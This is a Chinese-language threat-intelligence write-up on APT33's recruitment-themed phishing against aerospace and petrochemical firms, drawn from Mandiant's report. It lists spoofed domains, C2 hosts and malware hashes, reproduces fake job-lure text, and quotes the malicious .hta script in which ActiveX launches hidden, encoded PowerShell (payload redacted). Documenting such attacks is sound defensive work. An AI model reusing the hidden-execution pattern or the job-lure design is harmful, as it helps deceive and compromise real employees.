# [APT] APT33仿冒航空航天招聘门户发送恶意HTA职位诱饵植入后门

* **攻击类型**：APT 招聘主题鱼叉式网络钓鱼（Windows）· 仿冒航空防务与石化企业动态域名、WebShell 批量仿冒发信、恶意 `.hta`（HTML Application）职位加载页面欺骗及隐藏 PowerShell 自动拉取定制后门
* **活跃时间与地区**：至少自 2013 年起活动，本案披露核心行动集中于 2016 年中至 2017 年 5 月 · 波及美国航空航天企业、沙特阿拉伯拥有航空资产的商业集团及石化企业、韩国炼油与石化企业 · 2016 年通过 `ALFA TEaM Shell` 钓鱼模块向目标行业员工发送了**数百封**定向鱼叉钓鱼邮件
* **涉事软件与样本**：
  * **威胁行为体与发信工具**：`APT33`（伊朗背景，活动时间高度吻合 `+0430 UTC` 伊朗夏令时及周六至周三工作周，相关 `TURNEDUP` 样本 PDB 路径关联开发者代号 `xman_1365_x`） · 发信使用公开工具 `ALFA TEaM Shell`（`ALFASHELL v2 - Fake Mail` 模块）
  * **仿冒航空/防务企业钓鱼域名**：`boeing.servehttp[.]com`（仿冒 Boeing）、`alsalam.ddns[.]net`（仿冒 Alsalam Aircraft Company）、`ngaaksa.ddns[.]net` 与 `ngaaksa.sytes[.]net`（仿冒 Northrop Grumman Aviation Arabia / NGAAKSA）、`vinnellarabia.myftp[.]org`（仿冒 Vinnell Arabia）
  * **恶意载荷与工具家族**：定制后门 `TURNEDUP`（MD5 如 `c57c5529d91cffef3ec8dadf61c5ffb2`、`c02689449a4ce73ec79a52595ab590f6` 等 30 余个样本，部分可溯至 2013 年 4 月）、定制释放器 `DROPSHOT`（MD5 `8e67f4c98754a2373a49eaf53425d79a` 投放 `TURNEDUP`；另有 MD5 `0ccc9ec82f1d44c243329014b82d3125` 与 `fb21f3cea1aa051ba2a45e75d46b98b8` 关联释放擦除木马 `SHAPESHIFT`）、公开远控 `NANOCORE`（MD5 `3f5329cf2a829f8840ba6a903f17a1bf`、`10f58774cd52f71cd4438547c39b1aa7`）及 `NETWIRE`（MD5 `663c18cfcedd90a3c91a09478f1e91bc`、`6f1d5c57b3b415edc3767b079999dd50`）
  * **C2 基础设施**：`TURNEDUP` C2（`www.chromup[.]com`、`www.securityupdated[.]com`、`googlmail[.]net`、`www.googlmail[.]net`、`microsoftupdated[.]net`、`syn.broadcaster[.]rocks`）、`NANOCORE` C2（`managehelpdesk[.]com`、`microsoftupdated[.]com`、`osupd[.]com`）、`NETWIRE` C2（`mywinnetwork.ddns[.]net`）

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：仿冒航空防务域名搭建与招聘主题鱼叉邮件批量投递

* **行为序列与强迫交互**：
  1. APT33 预先注册多个高度仿冒美国与沙特合资航空维护、军民用培训及防务支持企业的动态域名（如 `boeing.servehttp[.]com`、`alsalam.ddns[.]net`、`ngaaksa.ddns[.]net`、`vinnellarabia.myftp[.]org`）。
  2. 2016 年至 2017 年 5 月间，攻击者利用 `ALFA TEaM Shell`（`ALFASHELL`）内置的“Fake Mail”钓鱼模块，面向美国、沙特与韩国航空航天及石化企业员工发送了数百封招聘主题鱼叉邮件。邮件正文高度逼真地列出具体空缺岗位、薪资待遇、指向被仿冒企业官方招聘网站的链接，甚至附上正版公司的「平等就业机会声明」（Equal Opportunity hiring statement）。（在少数操作失误案例中，攻击者误留了工具默认参数发信，但几分钟后即向同一批收件人补发了清除默认值后的正式钓鱼邮件。）
* **真实诱骗原话 / 界面文案**：

> **【原文转述话术（招聘邮件内容特征）】**
> * 邮件围绕沙特石化或航空防务合作企业的高薪空缺职位展开，内含具体岗位名称与薪资说明、指向被仿冒公司正规招聘网站的链接及官方格式的平等就业机会声明（Equal Opportunity hiring statement），并附带指向恶意 `.hta` 文件的下载链接。
>
> **【发信操作失误残留的 `ALFA Shell` 工具默认文本】**
> * 发件人：`solevisible@gmail[.]com`
> * 邮件主题：`"your site hacked by me"`（“你的网站被我黑了”）
> * 邮件正文：`"Hi Dear Admin"`（“你好，亲爱的管理员”）

#### 阶段 2：诱导点击招聘链接下载并运行恶意 `.hta` 职位文件

* **行为序列与强迫交互**：
  1. 在岗的航空航天或石化行业从业人员被高薪职位与逼真企业背景吸引后，点击钓鱼邮件中的链接，将恶意 HTML 应用程序（`.hta`）下载至本地并双击打开（在 2017 年 5 月针对沙特与韩国商业集团的行动中，亦使用以沙特石化公司职位空缺为诱饵的恶意文件）。
* **真实诱骗原话 / 界面文案**：

> **【原文转述话术（`.hta` 职位诱饵引导目的）】**
> * 邮件将 `.hta` 链接包装为具体航空或石化招聘岗位的详细说明文件，引导目标在本地运行以查阅职位详情与知名求职网站上的对应岗位链接。

#### 阶段 3：`.hta` 伪装加载页面与真实招聘信息前端掩护

* **行为序列与强迫交互**：
  1. 目标人员打开 `.hta` 文件后，系统 `mshta.exe` 渲染出看似正常的招聘职位网页窗口：窗口标题直接显示真实的目标企业及工作地点岗位名称（例如沙特利雅得的 `Alsalam Aircraft Company` 供应链专员岗位），页面正中央先显示加粗标题提示正在加载，随后展示具体职位描述并引导至主流合法招聘网站上的真实职位页面，消除受害者疑虑。

![阶段 3 实景（报告原图）：APT33 恶意 .hta 职位诱饵页面与隐藏 PowerShell 执行脚本节选](../assets/report_screenshots/p5_apt/cloud-google-com-3a31d5bc7a_fa09e784.png)

* **真实诱骗原话 / 界面文案**：

> **【恶意 `.hta` 窗口标题与页面加载提示原文】**
> * 窗口标题（`<title>`）：`"Supply Specialist , Riyadh, Alsalam Aircraft Company"`（“供应链专员，利雅得，Alsalam 航空器公司”）
> * 页面提示（`<h1>`）：`"Please Wait. Loading ... "`（“请稍候。正在加载……”）

#### 阶段 4：隐藏窗口 PowerShell 静默下载并植入 `TURNEDUP` / `NANOCORE` / `NETWIRE`

* **行为序列与强迫交互**：
  1. 在前台显示 `"Please Wait. Loading ... "` 与招聘正文的同时，`.hta` 内部 `<script>` 脚本段无声实例化 `WScript.Shell` ActiveX 对象，以参数 `0`（完全隐藏窗口）调用 `cmd.exe` 执行经 Base64 编码的隐藏 PowerShell 指令（`powershell -window hidden -enc ...`）。
  2. 该隐藏脚本从后台拉取并部署 APT33 定制后门 `TURNEDUP`（或配合 `DROPSHOT` 释放器投放；另在部分入侵中配合使用 `NANOCORE`、`NETWIRE` 窃取本地凭据）。`TURNEDUP` 回连 `www.chromup[.]com`、`googlmail[.]net` 等仿冒域名 C2 后，执行文件上传/下载、开启反向 Shell、桌面截屏及系统侦察等战略间谍窃密活动。
* **真实诱骗原话 / 界面文案**：本阶段为隐藏窗口后台脚本拉取载荷与远控回连，无新增面向用户的提示文案。

---

### 真实样本静态逆向与代码对抗特征

* **恶意 `.hta` 职位诱饵内嵌双面代码结构**：
  * 前端 `<head>` 与 `<h1>` 伪装为 `Alsalam Aircraft Company` 利雅得供应链专员招聘页并引用合法招聘站点岗位描述，后端 `<script>` 通过 ActiveX 隐藏执行编码后的 PowerShell 载荷下载链：
    ```html
    <h1>Please Wait. Loading ... </h1>
    <head>
    <title>Supply Specialist , Riyadh, Alsalam Aircraft Company</title>
    </head>
    ...
    <script>
    a=new ActiveXObject("WScript.Shell");
    a.run('%windir%\\System32\\cmd.exe /c powershell -window hidden -enc <redacted encoded command>', 0);
    </script>
    ```
* **定制工具链与反取证特征**：
  * **`TURNEDUP` 与伊朗开发者溯源**：多个 `TURNEDUP` 样本的 PDB 调试路径中包含伊朗程序员代号 `xman_1365_x`（关联伊朗编程论坛 Barnamenevis 及黑客论坛 Shabgard/Ashiyane）。
  * **`DROPSHOT` 释放器与擦除木马关联**：`DROPSHOT`（又称 Stonedrill）内部嵌入波斯语（Farsi）资源段、采用高级反模拟（anti-emulation）技术、通过外部脚本自删除并采用内存注入而非外部驱动部署；在部分样本中除投放 `TURNEDUP` 外，亦关联释放具备磁盘/卷/文件擦除能力的破坏性木马 `SHAPESHIFT`，部分 `DROPSHOT` 样本（`0ccc9ec82f1d44c243329014b82d3125`、`fb21f3cea1aa051ba2a45e75d46b98b8`）存在编译时间戳篡改（timestomped）。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [Mandiant / Google Cloud Blog: APT33 Insights into Iranian Cyber Espionage](https://cloud.google.com/blog/topics/threat-intelligence/apt33-insights-into-iranian-cyber-espionage)
